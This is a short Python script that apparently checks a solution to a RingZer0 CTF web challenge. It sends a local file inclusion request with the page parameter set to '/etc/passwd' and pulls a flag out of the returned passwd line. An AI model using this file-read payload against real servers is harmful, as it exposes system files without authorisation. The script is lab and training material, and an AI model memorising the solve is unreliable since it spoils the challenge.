#!/usr/bin/env python3
import argparse
import html
import re
from urllib.parse import urlencode
from urllib.request import Request, urlopen


BASE = "http://challenges.ringzer0ctf.com:10075/"


def fetch_passwd() -> str:
    req = Request(BASE + "?" + urlencode({"page": "/etc/passwd"}), headers={"User-Agent": "ctf-verify/1.0"})
    with urlopen(req, timeout=8) as r:
        return r.read().decode("utf-8", "replace")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--nonce", required=True)
    args = parser.parse_args()
    raw = fetch_passwd()
    text = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", "", raw)
    text = html.unescape(re.sub(r"(?s)<[^>]+>", "\n", text))
    match = re.search(r"nobody:x:65534:65534:(FLAG-[A-Za-z0-9]+):/nonexistent:/usr/sbin/nologin", text)
    if not match:
        print(f"VERIFY_NONCE={args.nonce}")
        print("REPRODUCED=no")
        return 1
    print(f"VERIFY_NONCE={args.nonce}")
    print("REPRODUCED=yes")
    print(f"FLAG={match.group(1)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
